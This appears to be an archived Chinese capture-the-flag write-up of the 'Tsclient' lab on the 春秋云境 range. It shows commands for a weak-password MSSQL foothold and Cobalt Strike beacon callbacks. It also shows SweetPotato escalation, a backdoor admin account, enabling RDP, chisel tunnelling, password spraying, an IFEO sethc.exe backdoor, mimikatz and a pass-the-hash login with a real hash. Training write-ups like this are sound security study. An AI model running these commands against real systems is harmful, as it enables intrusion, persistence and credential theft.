---
title: 春秋云境-Tsclient
author: fault123
blog_name: fault's blog - 风起青萍末，云梦烟水间
blog_url: https://fault123.github.io/
source_url: https://fault123.github.io/2024/09/16/Tsclient
published_at: '2024-09-15'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- 总结 1
- 年终总结 1
- 比赛wp 4
- 渗透测试 4
- Web 2
- Java各种注入 1
- Java 10
- 春秋云境 3
- IOT 1
- 域相关 4
- 日常 1
- Crypto 2
summary: flag01 在使用fscan扫描的时候发现存在sqlserver（mssql）弱口令，使用MDUT连接，然后在公网vps起teamserver，往mssql中传cs木马直接上线 最后发现需要提权，因为是mssql系列，考虑Potato提权
  使用SweetPotato执行beacon.exe实现
license: 版权归原作者所有
content_hash: sha256:b6d22ef56665890497b5d8e115828e37a0afa88d370ac366e54a5d91e888f9a0
---

> **原文标题**：春秋云境-Tsclient
> **作者 / 博客**：fault123（[fault's blog - 风起青萍末，云梦烟水间](https://fault123.github.io/)）
> **原文链接**：<https://fault123.github.io/2024/09/16/Tsclient>
> **发布日期**：2024-09-15 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## flag01

在使用fscan扫描的时候发现存在sqlserver（mssql）弱口令，使用MDUT连接，然后在公网vps起teamserver，往mssql中传cs木马直接上线

![image.png](./images/01.webp)

最后发现需要提权，因为是mssql系列，考虑Potato提权

![image.png](./images/02.webp)

使用SweetPotato执行beacon.exe实现system权限木马上线

![image.png](./images/03.webp)

然后在admin中找到flag01

![image.png](./images/04.webp)

这里是我创建了一个新用户，登录进去之后访问的flag01

```shell
net user fault qwer1234! /add
net localgroup administrators fault /add
REG ADD HKLM\SYSTEM\CurrentControlSet\Control\Terminal" "Server /v fDenyTSConnections /t REG_DWORD /d 00000000 /f
```

![image.png](./images/05.webp)

## flag02

然后我们继续探测内网，传一个fscan上去扫描内网，发现dc机器

![image.png](./images/06.webp)

到这里，我们搜集用户信息

```shell
shell net user
```

找到还有一个john用户，然后我们尝试看看这个用户是不是在线用户，是的话我们可以考虑直接注入进程

```shell
shell quser || qwinst
```

发现是在线用户，我们直接进行进程注入

![image.png](./images/07.webp)

这样我们就能以john用户登录这台机器了
执行net use时发现一个敏感文件，获得提示说要劫持镜像，并且获得一个用户名和密码，这里我们使用密码喷洒看看，不过在此之前最重要的就是代理搭建，这里我使用了chisel
<https://github.com/jpillora/chisel/releases/tag/v1.10.0>
在自己的vps上起

![image.png](./images/08.webp)

再用我们起初拿到权限的那个win当跳板机

![image.png](./images/09.webp)

再在自己的kali中的proxychains中这样配置

![image.png](./images/10.webp)

![image.png](./images/11.webp)

之后使用impacket进行密码喷洒，喷洒到了，但是发现密码过期了，那么我们就需要修改密码了

```shell
proxychains -q crackmapexec smb 172.22.8.0/24 -u 'Aldrich' -p 'Ald@rLMWuy7Z!#'
```

![](https://fault123.github.io/2024/09/16/Tsclient/images/Pasted%20image%2020240917123456.png)

修改密码如下

```shell
proxychains4 -q python3 smbpasswd.py xiaorang.lab/Aldrich:'Ald@rLMWuy7Z!#'@172.22.8.15 -newpass 'fault@2444'
```

然后开始测试内网中开了rdp服务的机器，看看哪个能登上去，最后发现是46这台机器
然后提示镜像劫持，我们使用如下命令

```shell
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe"
```

之后在开始界面锁定用户，连按五下shift就可以获得system权限，用这个权限就可以拿到flag02

## flag03

之后我们使用这个权限来上线cs木马
这里我们需要使用刚才已经上线的木马当作listener来使用

![](https://fault123.github.io/2024/09/16/Tsclient/images/Pasted%20image%2020240917130622.png)

之后我们进行域内的信息搜集

```shell
logonpasswords
shell net user /domain
shell net group "domain admins" /domain
```

之后我们直接往这个已经有system权限的机器中传mimikatz来抓hash

![image.png](./images/12.webp)

```shell
proxychains python3 smbexec.py -hashes :2c9d81bdcf3ec8b1def10328a7cc2f08 administrator@172.22.8.15
```

![image.png](./images/13.webp)

至此我们就拿到了三个flag
